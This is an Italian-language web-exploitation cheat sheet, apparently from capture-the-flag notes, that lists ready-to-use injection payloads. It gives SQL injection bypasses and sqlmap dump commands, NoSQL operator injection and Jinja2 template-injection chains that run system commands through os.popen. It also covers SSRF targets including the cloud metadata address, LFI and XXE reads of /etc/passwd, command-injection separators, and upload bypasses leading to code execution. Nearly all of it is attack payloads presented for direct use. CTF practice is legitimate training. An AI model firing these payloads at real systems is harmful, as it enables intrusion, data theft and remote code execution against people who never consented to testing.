# WEB — Injection: SQLi, NoSQLi, SSTI, SSRF, LFI, command injection, XXE

Keyword per `./search.sh`: sqli, sql injection, union, blind, time-based, sqlmap, nosql, ssti, template injection, ssrf, lfi, path traversal, rce, command injection, xxe, upload.

Riconosci dall'input dove finisce il tuo dato (query SQL, template, path, comando di sistema, parser XML) e rompilo.

## SQL injection
- **Logica/auth bypass**: `' OR '1'='1' -- -`, `admin'-- -`, `') OR ('1'='1`.
- **UNION**: trova n colonne (`ORDER BY n` finché errore) poi `-1 UNION SELECT 1,2,3-- -`; estrai: `UNION SELECT table_name,2 FROM information_schema.tables-- -`.
- **Blind booleana**: `' AND SUBSTR((SELECT flag FROM ..),1,1)='a`; automatizza con script o `sqlmap`.
- **Time-based**: `' AND SLEEP(5)-- -` / `' AND pg_sleep(5)-- -`; inferisci dai tempi di risposta.
- Automatico: `sqlmap -u 'URL?id=1' --batch --dump` (`--data` per POST, `--level/--risk`, `--technique`).
- DB diversi: commenti `-- -` / `#` / `/* */`; stringhe `||`/`CONCAT`; MySQL `information_schema`, Postgres `pg_*`, SQLite `sqlite_master`.

## NoSQL (Mongo)
`{"user":"admin","pass":{"$ne":null}}` / `{"$gt":""}`; in query string `user[$ne]=1`.

## SSTI (template injection)
Test: `{{7*7}}` / `${7*7}` / `<%= 7*7 %>`. Se 49 → inietta. Jinja2 (Python/Flask):
```
{{ ''.__class__.__mro__[1].__subclasses__() }}       # trova una subclass utile
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('cat flag').read() }}
```

## SSRF
Il server fa una richiesta per te → punta a `http://127.0.0.1/`, `http://localhost:PORT`, metadata cloud `http://169.254.169.254/`. Bypass: `http://127.1`, `http://[::1]`, decimale, redirector, `file://`, `gopher://`.

## LFI / path traversal
`?page=../../../../etc/passwd`; wrapper PHP `php://filter/convert.base64-encode/resource=index.php` (legge il sorgente), `data://`, log poisoning → RCE. Traversal file: `....//`, `%2e%2e%2f`, encoding doppio.

## Command injection
`; id`, `| id`, `$(id)`, `` `id` ``, `%0a id`; esfiltra `cat flag*`. Blind → time (`; sleep 5`) o out-of-band.

## XXE
`<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]> ... &xxe;` nei body XML; OOB per blind.

## Upload
Bypass estensione (`.php5`, `.phtml`, doppia `.php.jpg`), content-type, magic byte + `.php`, `.htaccess`. Poi raggiungi il file caricato per RCE.
